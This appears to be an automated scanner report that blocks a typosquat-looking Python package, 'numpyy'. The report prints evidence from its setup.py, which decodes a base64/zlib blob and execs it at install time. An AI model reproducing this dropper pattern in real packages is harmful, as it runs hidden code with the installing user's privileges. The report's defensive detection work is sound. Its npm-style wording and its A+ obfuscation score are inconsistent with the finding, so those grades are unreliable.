Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `numpyy`

Block because:
- **HIGH dynamic-eval** — Uses eval / new Function / vm — can execute strings as code at runtime. (`setup.py`)
- **MEDIUM behavioral-coverage** — Behavioral analysis is incomplete; collected source bytes do not establish semantic coverage. (`setup.py`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: F (30/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A+ (100/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: A (95/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A (95/100, weight 5%)

Findings:
- **HIGH - code-execution** in `setup.py`: setup.py runs during `pip install` and here executes a dynamically decoded or network-fetched payload (exec/eval/compile over base64/marshal/zlib, or a fetched body). This is the sdist-dropper shape — code the installing user never sees runs with their privileges at install time.
  Evidence: `rt zlib, base64 _blob = base64.b64decode("eJwLSS0uUShJLS5RSMwrKUosSVUoLknMK04FAKW8CJU=") exec(compile(zlib.decompress(_blob), "<config>", "exec")) setup(name="numpyy", version="1`
- **MEDIUM - unsupported-behavior** in `setup.py`: Python module behavior is not modeled. Manifest, vulnerability and text checks cannot establish behavioral safety, including import-time execution.
  Evidence: `1 Python source file(s) require behavioral review`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
